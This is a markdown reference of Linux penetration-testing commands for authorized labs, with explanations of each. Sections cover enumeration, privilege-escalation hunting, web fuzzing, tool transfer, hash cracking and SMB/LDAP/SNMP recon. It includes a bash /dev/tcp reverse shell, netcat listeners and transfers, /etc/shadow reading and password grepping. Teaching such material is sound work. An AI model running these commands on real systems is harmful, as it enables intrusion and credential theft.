# Linux Red Team Commands

Commands a penetration tester uses on Linux during an **authorized** engagement or lab
(for example a practice VM, TryHackMe, Hack The Box, or OverTheWire).

> Run these only in a lab or in an approved scope. Almost everything here leaves traces in
> logs; that is exactly what the blue team needs to learn from.

Shell used: **bash**. Most commands work the same on Debian/Ubuntu, RHEL/Fedora, and Kali.

---

## 1. Know where you are

### `id`
- **What it does:** Shows your user ID (UID), primary group (GID), and all groups.
- **Use case:** First command on a shell: "Am I root? What groups am I in?"
- **Example:**
  ```bash
  id
  ```
- **Explain:** `uid=0(root)` means root. Membership in `docker`, `lxd`, or `disk` is an escalation path.

### `whoami` and `hostname`
- **Example:**
  ```bash
  whoami; hostname
  ```
- **Explain:** `;` runs commands one after another. Shows user and machine name.

### `uname -a` and `cat /etc/os-release`
- **What it does:** Kernel version and distribution name/version.
- **Use case:** Match the kernel to known local privilege escalation CVEs.
- **Example:**
  ```bash
  uname -a && cat /etc/os-release
  ```
- **Explain:** `&&` runs the second command only if the first succeeds. Old kernels (for example 4.x with known
  CVEs) are a common finding.

### `lscpu` and `lsblk`
- **What it does:** `lscpu` shows CPU architecture and core count; `lsblk` lists block devices (disks, partitions, mounted volumes).
- **Use case:** Architecture (`x86_64` vs `aarch64`) determines which compiled exploit or binary (for example a static `nc` or a precompiled privesc PoC) will actually run. `lsblk` can reveal an unmounted disk or a second partition worth exploring.
- **Example:**
  ```bash
  lscpu | grep Architecture; lsblk -f
  ```
- **Explain:** `-f` on `lsblk` adds filesystem type and label, useful for spotting an extra ext4/NTFS volume.

### `mount` and `/etc/fstab`
- **What it does:** `mount` (no args) lists currently mounted filesystems and their options; `/etc/fstab` lists filesystems mounted at boot.
- **Use case:** Look for `noexec`/`nosuid` missing on a writable mount (for example `/tmp` mounted without `noexec`), or an NFS share defined in `fstab` worth inspecting.
- **Example:**
  ```bash
  mount | column -t && cat /etc/fstab
  ```
- **Explain:** `column -t` aligns output into readable columns. Compare mount options against what `fstab` expects — a drifted mount can mean something was manually remounted.

### Environment and `PATH`
- **Example:**
  ```bash
  env | sort
  ```
- **Explain:** Shows environment variables. Look for passwords, API keys, or writable directories in `PATH`.

### Shell history inspection
- **What it does:** Reviews what commands were previously run interactively, beyond just `cat`-ing the history file.
- **Use case:** `history` shows the current session's buffer (including commands not yet flushed to disk); checking `HISTFILE` and timestamps helps rebuild a timeline of what an earlier user (or you, across a long engagement) actually did.
- **Example:**
  ```bash
  history | tail -50; echo $HISTFILE $HISTSIZE
  ```
- **Explain:** `history` reads the in-memory command list for the current shell. `$HISTFILE` shows where it will be saved (usually `~/.bash_history`), `$HISTSIZE` how many lines are kept. Note: on some hardened hosts `HISTFILE` is unset or redirected to `/dev/null` on purpose — treat the absence of history as a finding, not a dead end.

---

## 2. Users and credentials

### Local users with a login shell
- **Example:**
  ```bash
  grep -vE "nologin|false" /etc/passwd
  ```
- **Explain:** `-v` inverts the match, so this shows accounts that can log in interactively.

### UID 0 accounts (should only be root)
- **Example:**
  ```bash
  awk -F: '($3 == 0) {print $1}' /etc/passwd
  ```
- **Explain:** `-F:` uses colon as the field separator. The third field is the UID. Any name other than `root` with UID 0
  is a backdoor.

### Checking readability of `/etc/passwd` and `/etc/shadow`
- **What it does:** Confirms the actual file permissions on the two files that hold account and password-hash data.
- **Use case:** `/etc/passwd` is world-readable by design, but if `/etc/shadow` is also readable by a non-root user, every password hash on the box is exposed to any local account or web-shell user — a critical finding by itself, even before you crack anything.
- **Example:**
  ```bash
  ls -l /etc/passwd /etc/shadow
  ```
- **Explain:** `-l` shows permission bits and owner. `/etc/shadow` should read `-rw-r-----` (or stricter) owned by `root:shadow`. Anything with a world-read bit (`...r--`) set on `/etc/shadow` is a misconfiguration worth flagging immediately.

### `id` and `groups` together
- **Example:**
  ```bash
  id; groups
  ```
- **Explain:** `id` gives UID/GID/all-groups in one line; `groups` lists just the group names for the current (or a named) user, e.g. `groups www-data`. Useful for quickly checking a service account's group memberships without parsing `id` output.

### Password hashes (only readable as root - LAB)
- **Example:**
  ```bash
  sudo cat /etc/shadow
  ```
- **Explain:** Holds password hashes. In reports, state that hashes were readable and by whom; do not paste them.

### Sudo rights - the most common escalation check
- **Example:**
  ```bash
  sudo -l
  ```
- **Explain:** Lists commands you can run as root without a password. Entries like `NOPASSWD: /usr/bin/vim` or
  `(ALL) NOPASSWD: ALL` are critical findings. Check each binary on GTFOBins. Even a single allowed binary that GTFOBins lists as a shell-escape (e.g. `less`, `awk`, `find`) is enough to go from a limited user to root — always run this command on every new shell you get.

### SSH keys and authorized keys
- **Example:**
  ```bash
  find / -name "authorized_keys" 2>/dev/null
  find / -name "id_rsa" 2>/dev/null
  ```
- **Explain:** `2>/dev/null` hides permission-denied errors. Private keys left readable in home folders are findings.

### Bash history (often contains typed passwords)
- **Example:**
  ```bash
  cat ~/.bash_history
  grep -ri "password" /home 2>/dev/null
  ```
- **Explain:** `-r` recursive, `-i` ignore case. Credentials typed on the command line end up in history files.

---

## 3. Processes, services, and cron

### Running processes as a tree
- **Example:**
  ```bash
  ps auxf
  ```
- **Explain:** `a` all users, `u` user-oriented columns, `x` include processes without a terminal, `f` tree view.

### Processes running as root with arguments
- **Example:**
  ```bash
  ps -eo user,pid,cmd | grep "^root"
  ```
- **Explain:** Root processes that read config or scripts from writable locations can be hijacked.

### Cron jobs (system and user)
- **Example:**
  ```bash
  crontab -l; cat /etc/crontab; ls -la /etc/cron.d/
  ```
- **Explain:** Scheduled jobs run as root in many cases. If a root job calls a script you can write to, that is an escalation path.

### Systemd timers and services
- **Example:**
  ```bash
  systemctl list-timers --all
  systemctl list-unit-files --type=service --state=enabled
  ```
- **Explain:** Timers are the modern cron. Check enabled services for writable `ExecStart=` files.

### Enumerating all active units (broader sweep)
- **What it does:** Lists every loaded systemd unit of a given type, not just enabled ones.
- **Use case:** Some persistence mechanisms run as a `service` unit that was started manually (`systemctl start`) without ever being `enabled`, so it won't show up in an "enabled" filter. This catches it.
- **Example:**
  ```bash
  systemctl list-units --type=service --all
  ```
- **Explain:** `--all` includes inactive and one-shot units too. Scan the `LOAD`/`ACTIVE`/`SUB` columns for anything unexpected, then `systemctl cat <unit>` to read its definition.

---

## 4. Files and permissions (escalation hunting)

### SUID binaries (run with owner's rights)
- **Example:**
  ```bash
  find / -perm -4000 -type f 2>/dev/null
  ```
- **Explain:** `-perm -4000` finds files with the SetUID bit. Standard ones (`passwd`, `sudo`, `mount`) are normal.
  Unusual ones (`vim`, `find`, `python`) can be abused. Check GTFOBins.

### SGID binaries (run with group's rights)
- **What it does:** Finds files with the SetGID bit, the group-level counterpart to SUID.
- **Use case:** An SGID binary runs with the privileges of its **owning group** rather than the user running it. If an SGID binary is owned by a privileged group (e.g. `shadow`, `disk`), running it can leak data or grant group-level access you didn't have — for example an SGID-`shadow` binary that can be tricked into reading `/etc/shadow`.
- **Example:**
  ```bash
  find / -perm -2000 -type f 2>/dev/null
  ```
- **Explain:** `-perm -2000` matches the SetGID bit the same way `-4000` matches SetUID. Cross-check each hit's owning group with `ls -l` and compare against GTFOBins' SGID section.

### Writable files and folders
- **Example:**
  ```bash
  find / -writable -type f 2>/dev/null | grep -v -e "^/proc" -e "^/sys" -e "^/dev" | head -50
  ```
- **Explain:** Lists writable files, excluding virtual file systems. Writable scripts run by root are critical.

### World-writable directories without sticky bit
- **Example:**
  ```bash
  find / -xdev -type d -perm -0002 ! -perm -1000 2>/dev/null
  ```
- **Explain:** `-0002` = others can write. `! -perm -1000` = no sticky bit. Anyone can delete files in these.

### Linux capabilities (a quieter alternative to SUID)
- **Example:**
  ```bash
  getcap -r / 2>/dev/null
  ```
- **Explain:** Lists binaries with extra capabilities such as `cap_setuid+ep`. A capability on an
  interpreter (python, perl) can give root.

### Config files with secrets
- **Example:**
  ```bash
  grep -rIiE "password|passwd|secret|api_key" /etc /var/www /opt 2>/dev/null | head -50
  ```
- **Explain:** `-r` recursive, `-I` skip binary files, `-i` ignore case, `-E` extended regex.

### Mounted file systems and NFS exports
- **Example:**
  ```bash
  mount | column -t
  cat /etc/exports
  ```
- **Explain:** `no_root_squash` in `/etc/exports` lets a root user on a client be root on the share - a known escalation.

---

## 5. Network enumeration

### Interfaces and IP addresses
- **Example:**
  ```bash
  ip -br a
  ```
- **Explain:** `-br` brief output. Multiple interfaces (dual-homed host) mean you can pivot.

### Routing table
- **What it does:** Shows the kernel's routing table — which networks are reachable and via which gateway/interface.
- **Use case:** Reveals additional internal subnets a dual-homed or VPN-connected host can reach that you cannot hit directly yet — a map for where to pivot next.
- **Example:**
  ```bash
  ip route
  ```
- **Explain:** The `default via ...` line is the default gateway. Any route to a subnet other than your current one (e.g. `10.50.0.0/24 dev eth1`) is a new network to enumerate through this host.

### ARP table (locally visible hosts)
- **What it does:** Lists IP-to-MAC mappings the host has already resolved, i.e. hosts it has recently talked to on the local segment.
- **Use case:** A cheap way to discover neighbors on the same L2 segment without sending any new traffic.
- **Example:**
  ```bash
  arp -a
  ```
- **Explain:** Each line is `hostname (ip) at mac [ether] on iface`. Cross-reference IPs here against `ip route` to find hosts on networks you have not scanned yet.

### Listening services
- **Example:**
  ```bash
  ss -tulpn
  ```
- **Explain:** Services bound to `127.0.0.1` are only local. Reach them through an SSH tunnel for testing (in scope):
  `ssh -L 8080:127.0.0.1:8080 user@target` forwards your local port 8080 to the target's internal port 8080.

### Static name resolution and DNS config
- **What it does:** `/etc/hosts` holds manual hostname-to-IP overrides; `/etc/resolv.conf` holds the DNS resolvers in use.
- **Use case:** `/etc/hosts` entries often reveal internal hostnames (e.g. `10.0.0.5 internal-db.corp.local`) that are not in public DNS at all — free recon for your next target. `/etc/resolv.conf` tells you which DNS server the box actually asks, which may itself be an internal, attackable service.
- **Example:**
  ```bash
  cat /etc/hosts /etc/resolv.conf
  ```
- **Explain:** Treat every hostname found here as a new target to add to scope discussions (if in-scope) or at least to your notes.

### Internal network sweep from a foothold
- **Example:**
  ```bash
  for i in $(seq 1 254); do ping -c1 -W1 10.0.0.$i >/dev/null && echo "10.0.0.$i up"; done
  ```
- **Explain:** `seq 1 254` generates numbers; each host gets one ping with a 1-second timeout. Slow but needs no tools.
  Prefer `nmap -sn` if installed.

### Active Directory integration check (if the Linux box is joined)
- **Example:**
  ```bash
  realm list
  cat /etc/sssd/sssd.conf
  ```
- **Explain:** Shows if the host is joined to a domain via SSSD or Samba, which may expose domain credentials in cache.

---

## 6. Web application recon (in scope only)

### Checking response headers with `curl -I`
- **What it does:** Sends a HEAD request and prints only the response headers, without downloading the body.
- **Use case:** Fast first look at a web target: server software/version, cookies being set, security headers present or missing (e.g. no `Content-Security-Policy`).
- **Example:**
  ```bash
  curl -I https://target.example.com
  ```
- **Explain:** `-I` (capital i) issues `HEAD` instead of `GET`. Look at `Server:`, `X-Powered-By:`, and `Set-Cookie:` lines for fingerprinting clues.

### Sending custom headers with `curl`
- **What it does:** Adds or overrides request headers, useful for testing header-based auth, virtual hosts, or bypass attempts.
- **Use case:** Testing an app that trusts `X-Forwarded-For` for access control, or reaching a vhost that isn't in public DNS by setting `Host:` manually against an IP.
- **Example:**
  ```bash
  curl -s -H "Host: internal.target.local" -H "X-Forwarded-For: 127.0.0.1" http://10.0.0.15/admin
  ```
- **Explain:** Each `-H` adds one header. This requests `/admin` while pretending to be `internal.target.local` and to originate from `127.0.0.1` — a common technique for testing IP-allowlist bypasses (only where in scope).

### Directory and file brute force with gobuster
- **What it does:** Directory/file brute-forcing: it requests a huge list of candidate paths from a wordlist against a target and reports which ones exist (by status code), uncovering pages and endpoints not linked anywhere.
- **Example:**
  ```bash
  gobuster dir -u http://10.0.0.15/ -w /usr/share/wordlists/dirb/common.txt -t 20
  ```
- **Explain:** `dir` mode finds hidden paths using a wordlist. `-t 20` uses 20 threads. Keep threads low on production.

### Fast fuzzing with ffuf
- **Example:**
  ```bash
  ffuf -u http://10.0.0.15/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301
  ```
- **Explain:** `FUZZ` is replaced by each word. `-mc` shows only matching status codes (200 and 301 here).

### Directory brute force with dirsearch
- **What it does:** Another directory/file brute-forcer, similar in purpose to gobuster/ffuf but with built-in extension handling and recursive scanning.
- **Use case:** A good second opinion when gobuster or ffuf miss something, since wordlists and request handling differ slightly between tools.
- **Example:**
  ```bash
  dirsearch -u http://10.0.0.15/ -e php,txt,bak -t 20
  ```
- **Explain:** `-e php,txt,bak` appends each extension to every wordlist entry (tries `/config.php`, `/config.txt`, `/config.bak`, etc). `-t 20` sets thread count.

### Quick web vulnerability scan (LAB or authorized)
- **Example:**
  ```bash
  nikto -h http://10.0.0.15
  ```
- **Explain:** Checks for dangerous files, old server versions, and misconfigurations. Noisy; logged by web servers.

### Robots and sitemap
- **Example:**
  ```bash
  curl -s http://10.0.0.15/robots.txt
  ```
- **Explain:** `-s` silent. `robots.txt` often lists paths the owner wants hidden - a good place to look.

---

## 7. Exploit research

### Search the local Exploit-DB copy
- **What it does:** `searchsploit` is the command-line search tool for a local, offline mirror of Exploit-DB (bundled on Kali, installable elsewhere), so you can look up known exploits without touching the internet mid-engagement.
- **Use case:** Correlate it with version info you already gathered — an `nmap -sV` banner (e.g. `Apache httpd 2.4.49`), a Windows `systeminfo`/`wmic qfe` patch level, or a service version from `dpkg -l`/`rpm -qa` — to find a matching public exploit or PoC for that exact build.
- **Example:**
  ```bash
  searchsploit apache 2.4.49
  ```
- **Explain:** Searches titles (and with `-t`, descriptions) in the local copy for the given terms. `searchsploit -m <id>` copies a matching exploit's source to the current directory, and `searchsploit -x <id>` prints it without copying. Always read the code before running it — a surprising number of entries are proof-of-concept only, and some require editing offsets or paths to match your target.

### Automated local privilege escalation enumeration (LAB)
- **What it does:** Tools like **linPEAS** and **LinEnum** are shell scripts that automate the dozens of manual enumeration checks above (SUID, capabilities, cron, sudo rights, kernel version, writable files, credentials in config files, etc.) and colour-code the output by how likely each finding is to lead to privilege escalation.
- **Use case:** During an authorized engagement, once you have a low-privilege foothold, running an enumeration script saves a huge amount of manual checking time and rarely misses something a human would — but it is noisy (reads much of the filesystem) and should only be run where that activity is in scope.
- **Example:**
  ```bash
  ./linpeas.sh | tee linpeas-output.txt
  ```
- **Explain:** `tee` shows output on screen and saves it to a file at the same time. Read the highlighted (red/yellow) lines first; everything else is lower-priority background information. Always obtain the script from the official PEASS-ng repository and verify it before running it on a client's system.

---

## 8. Shells, file transfer, and pivoting (LAB ONLY)

### Upload/download with a simple web server
- **Attacker side:** `python3 -m http.server 8000`
- **Target side:** `curl -O http://10.0.0.5:8000/tool.sh`
- **Explain:** Starts a file server in the current folder. Target downloads with `curl -O` (keeps the file name).
  **Why this matters on an engagement:** getting tools (linPEAS, a privesc PoC, a static binary) onto a target is often necessary once you've landed a foothold, but every transfer is logged by the web server's access log and often by host-based monitoring too — note the time, source IP, and file name for your own report, since the blue team may ask you about it later.

### File transfer with `scp`
- **What it does:** Copies files over SSH, in either direction, reusing existing SSH credentials.
- **Use case:** The cleanest transfer method when you already have SSH access — no extra listener needed, and traffic is already expected/encrypted on that port.
- **Example:**
  ```bash
  scp tool.sh user@10.0.0.15:/tmp/tool.sh
  ```
- **Explain:** Copies the local `tool.sh` to `/tmp/tool.sh` on the remote host as `user`. Reverse the arguments to pull a file off the target instead.

### File transfer with `wget`
- **Example:**
  ```bash
  wget http://10.0.0.5:8000/tool.sh -O /tmp/tool.sh
  ```
- **Explain:** `-O` sets the output filename explicitly. Useful on minimal systems that have `wget` but not `curl`, or vice versa.

### File transfer with `nc` (no web server needed)
- **What it does:** Pipes a file directly between two hosts over a raw TCP connection, without HTTP.
- **Use case:** Useful when neither host has a convenient way to serve files, or when you want a transfer method that doesn't show up in a web server's access log.
- **Receiver side:** `nc -lvnp 4444 > received_file`
- **Sender side:** `nc 10.0.0.5 4444 < tool.sh`
- **Explain:** The receiver listens (`-l`) and redirects (`>`) incoming bytes to a file. The sender connects and redirects (`<`) the file's bytes into the connection. `-v` verbose, `-n` skip DNS, `-p` local port.

### Reverse shell listener (LAB ONLY)
- **Example:**
  ```bash
  nc -lvnp 4444
  ```
- **Explain:** Waits for a connection from a lab target on port 4444. Only use on your own lab machines.

### What a reverse shell is, and the standard teaching example (LAB ONLY)
- **What it does:** A *reverse shell* flips the normal connection direction: instead of the attacker connecting in to a service on the target (which may be blocked by a firewall), the **target** initiates an outbound connection back to the attacker's listener, which most firewalls allow by default since outbound traffic is usually far less restricted than inbound.
- **Use case:** Pentesters use this after achieving remote code execution on a target (e.g. through a vulnerable upload form or injected command) to turn a one-shot code execution bug into an interactive shell they can keep working in.
- **Example (bash `/dev/tcp`, LAB ONLY):**
  ```bash
  bash -i >& /dev/tcp/10.0.0.5/4444 0>&1
  ```
- **Explain, piece by piece:**
  - `bash -i` starts an *interactive* bash shell.
  - `/dev/tcp/10.0.0.5/4444` is a bash built-in special file: opening it for read/write transparently makes a TCP connection to `10.0.0.5` port `4444` (no `nc` needed on the target).
  - `>&` redirects both stdout and stderr into that connection, so everything the shell prints goes back to the attacker's listener.
  - `0>&1` redirects stdin from the same place file descriptor 1 (stdout) points to — i.e. the shell reads the commands the attacker types back through the same connection.
  - Net effect: the target's bash process is now fully wired to the attacker's `nc -lvnp 4444` listener. This is the standard example taught in nearly every intro pentest course; it is unobfuscated and intentionally simple for teaching, not an evasion technique.

### Stabilise a basic shell (after a lab connection)
- **Example:**
  ```bash
  python3 -c 'import pty; pty.spawn("/bin/bash")'
  ```
- **Explain:** Turns a raw shell into an interactive one so `su`, `sudo`, and arrow keys work.

### SSH tunnel to reach an internal service (pivot)
- **Example:**
  ```bash
  ssh -L 3306:10.10.0.20:3306 user@jump.lab.local
  ```
- **Explain:** Forwards your local port 3306 through the jump host to the internal database at 10.10.0.20.

---

## 9. Password cracking (after legitimately obtained hashes)

> Only crack hashes you obtained during an authorized assessment (e.g. from a readable `/etc/shadow`,
> a database dump, or a captured handshake that is in scope). Cracking stolen or out-of-scope hashes
> is not covered by this reference.

### Identifying a hash format
- **What it does:** Before cracking, you need to know what hash algorithm produced it — the format determines which "mode" to tell hashcat/john to use.
- **Use case:** A `/etc/shadow` line like `$6$randomsalt$longhash...` starts with `$6$`, which identifies it as SHA-512 crypt. Getting this wrong wastes enormous amounts of compute time trying to crack a hash with the wrong algorithm.
- **Example:**
  ```bash
  hashid '$6$abc123$longhashvaluehere'
  ```
- **Explain:** `hashid` inspects the structure of the hash string and suggests likely algorithms. Cross-check its guess against the context (e.g. `/etc/shadow` hashes are almost always `$1$`=MD5, `$5$`=SHA-256, or `$6$`=SHA-512).

### Cracking with `hashcat`
- **What it does:** GPU-accelerated password cracking: tries candidate passwords (from a wordlist, or generated rules/masks) against a hash until one matches.
- **Use case:** After legitimately extracting password hashes during an authorized assessment, cracking weak ones demonstrates real-world impact (e.g. "the admin's hash cracked in under a minute using the top 10,000 common passwords").
- **Example:**
  ```bash
  hashcat -m 1800 -a 0 shadow-hashes.txt /usr/share/wordlists/rockyou.txt
  ```
- **Explain:** `-m 1800` selects the hash mode for `sha512crypt` (the `$6$` format above — check `hashcat --help` for the right mode number for your hash type). `-a 0` is straight wordlist-attack mode. The last two arguments are the file of hashes and the wordlist.

### Cracking with `john` (John the Ripper)
- **What it does:** Another widely used password cracker, often preferred for its automatic hash-format detection and built-in rule sets.
- **Example:**
  ```bash
  john --wordlist=/usr/share/wordlists/rockyou.txt shadow-hashes.txt
  ```
- **Explain:** John auto-detects the hash format from the file contents in most cases. Run `john --show shadow-hashes.txt` afterward to print any hashes it has already cracked.

---

## 10. Docker and container escape awareness (brief)

> Full container and Kubernetes attack-surface coverage, including privileged container abuse and
> `docker.sock` exploitation walkthroughs, lives in `docker.md` — this section is a short pointer so
> you know what to look for while enumerating a host, not a complete container security guide.

### Spotting a mounted Docker socket
- **What it does:** Checks whether the Docker control socket is reachable from inside the current shell.
- **Use case:** If `/var/run/docker.sock` is present and writable from inside a container (or by your current user on a host), you can typically talk to the Docker daemon directly and spin up a new, privileged container that mounts the host filesystem — a well-known container-to-host escape.
- **Example:**
  ```bash
  ls -la /var/run/docker.sock 2>/dev/null && groups | grep -w docker
  ```
- **Explain:** The first check sees if the socket file exists and who owns/can access it; the second checks if your user is already in the `docker` group (which is equivalent to root on the host, since the Docker daemon runs as root). See `docker.md` for the actual escape commands and privileged-container checks.

### Checking for an exposed Kubernetes API (if the engagement scope includes a cluster)
- **What it does:** `kubectl get pods` lists running pods using whatever credentials are currently configured (a `kubeconfig` file, or a service-account token mounted inside a pod at `/var/run/secrets/kubernetes.io/serviceaccount/`).
- **Use case:** If an authorized engagement's scope explicitly includes a Kubernetes cluster and you land on a host (or inside a pod) that already has a usable `kubeconfig` or mounted service-account token, this is the fastest way to confirm you have live API access before going further. Full Kubernetes attack-surface coverage belongs in a dedicated Kubernetes-focused reference, not here — this is only a pointer for what to check while enumerating a Linux host that happens to sit near a cluster.
- **Example:**
  ```bash
  kubectl get pods -A
  ```
- **Explain:** `-A` (all-namespaces) shows pods across every namespace instead of just the current context's default — useful for a first look at what the cluster is running.

### Checking your own permissions with `kubectl auth can-i`
- **What it does:** Asks the API server directly whether the credentials you are currently using are allowed to perform a given verb on a given resource.
- **Use case:** Rather than guessing or triggering noisy "Forbidden" errors by trying actions one at a time, this tells you exactly what your current token can and cannot do — for example, whether you can create pods (which, combined with a permissive service account, is often an escalation path to node or cluster compromise).
- **Example:**
  ```bash
  kubectl auth can-i create pods --all-namespaces
  ```
- **Explain:** `can-i <verb> <resource>` returns a plain `yes` or `no`. `--all-namespaces` checks across the whole cluster rather than just the current namespace. Run `kubectl auth can-i --list` for a full table of what your identity is permitted to do.

---

## 11. Cleanup and reporting (red team ethics)

- Never delete logs or change system files outside the agreed scope. Clearing logs is a crime in a real engagement.
- Note every change you made (for example a test file you created) and remove it at the end, then record that you did.
- Record: **command, timestamp, host, output snippet, impact, fix**.
- Example fix text: *"Remove `NOPASSWD` for `/usr/bin/vim` in sudoers; use `visudo` to edit."*

---

## 12. SMB and Active Directory enumeration from Linux

> This section covers quick, built-in enumeration commands only. For full-featured attack tooling
> (crackmapexec/netexec, Impacket's full suite, BloodHound collection, Kerberos abuse, etc.), see
> `docs/exploitation-frameworks.md` — that is where the complete tool coverage lives.

### enum4linux-ng basics
- **What it does:** `enum4linux-ng` is an actively maintained rewrite of the classic `enum4linux` script. It talks SMB/RPC to a Windows or Samba host and pulls together shares, users, groups, OS version, and password policy in one run.
- **Use case:** The standard first pass against any Windows host or domain controller discovered during network enumeration, before diving into individual tools like `smbclient` or `rpcclient` by hand.
- **Example:**
  ```bash
  enum4linux-ng -A 10.0.0.15
  ```
- **Explain:** `-A` runs all of the basic enumeration checks at once (shares, users, groups, policy, OS info). Add `-oY results.yaml` to also save machine-readable output for later correlation.

### `smbclient -L` for listing shares
- **What it does:** Lists the SMB shares a server advertises, without actually mounting or authenticating to any of them.
- **Use case:** A fast, low-noise way to see what's exposed before deciding which shares are worth connecting to — and whether anonymous (null-session) access is even allowed.
- **Example:**
  ```bash
  smbclient -L //10.0.0.15/ -N
  ```
- **Explain:** `-L` lists shares instead of connecting to one. `-N` suppresses the password prompt and attempts a null (anonymous) session — if that succeeds and returns real share names, note it: anonymous SMB access is itself a finding.

### `rpcclient` basics (`enumdomusers`)
- **What it does:** Opens an MS-RPC session to a Windows/Samba host and lets you run interactive or scripted queries against it.
- **Use case:** `enumdomusers` pulls the full list of domain user accounts from a domain controller — useful for building a username list for later password-spraying or brute-force testing (where that activity is explicitly in scope).
- **Example:**
  ```bash
  rpcclient -U "" -N 10.0.0.15 -c enumdomusers
  ```
- **Explain:** `-U ""` supplies an empty username, `-N` skips the password prompt (together attempting a null session), and `-c` runs the one named command non-interactively instead of dropping into the `rpcclient>` prompt.

### crackmapexec / netexec (pointer only)
- **What it does:** crackmapexec (and its actively maintained successor, netexec/`nxc`) is a swiss-army-knife tool for SMB/WinRM/LDAP enumeration, credential spraying, and command execution across many hosts at once.
- **Use case:** Once you have even one credential (or a null session) and multiple Windows hosts in scope, it is usually faster than running `smbclient`/`rpcclient` host-by-host.
- **Cross-reference:** Full usage, modules, and examples are covered in `docs/exploitation-frameworks.md` — this entry is only a pointer so you know the tool exists while doing basic SMB/AD enumeration from a shell.

---

## 13. LDAP enumeration

### `ldapsearch` anonymous bind
- **What it does:** `ldapsearch` queries an LDAP directory (Active Directory's LDAP interface included) for entries under a given search base.
- **Use case:** Before trying to authenticate, always test whether the server accepts an **anonymous** bind — if it does, you can often pull the full directory structure (users, groups, computer objects, sometimes password policy) with no credentials at all.
- **Example:**
  ```bash
  ldapsearch -x -H ldap://10.0.0.15 -b "dc=corp,dc=local"
  ```
- **Explain:** `-x` selects simple authentication (and, without `-D`/`-w` to supply a bind DN and password, attempts an anonymous bind). `-H` gives the LDAP URI. `-b` sets the search base — the root of the directory tree to query, usually derived from the domain name (`corp.local` → `dc=corp,dc=local`).
- **Why this matters:** Anonymous LDAP bind being allowed at all is a classic finding worth reporting on its own, even before looking at what data it exposes — production directories should require authentication for any query beyond the rootDSE.

---

## 14. SNMP enumeration

### `snmpwalk` basic usage
- **What it does:** Walks an SNMP agent's MIB tree and dumps every value it can read, given a community string.
- **Use case:** Network devices, printers, and some servers still run SNMP for monitoring. A readable SNMP agent can leak system description, running processes, installed software, network interfaces, and sometimes routing tables — all without any login.
- **Example:**
  ```bash
  snmpwalk -v2c -c public 10.0.0.15
  ```
- **Explain:** `-v2c` selects SNMP version 2c (the common legacy version). `-c public` supplies the community string (SNMP's rough equivalent of a password).
- **Why this matters:** `public` (read) and `private` (write) are the factory-default community strings for most SNMP implementations. Finding either one still active on a production device is a classic, high-impact finding — a writable `private` string in particular can sometimes be used to reconfigure the device outright.
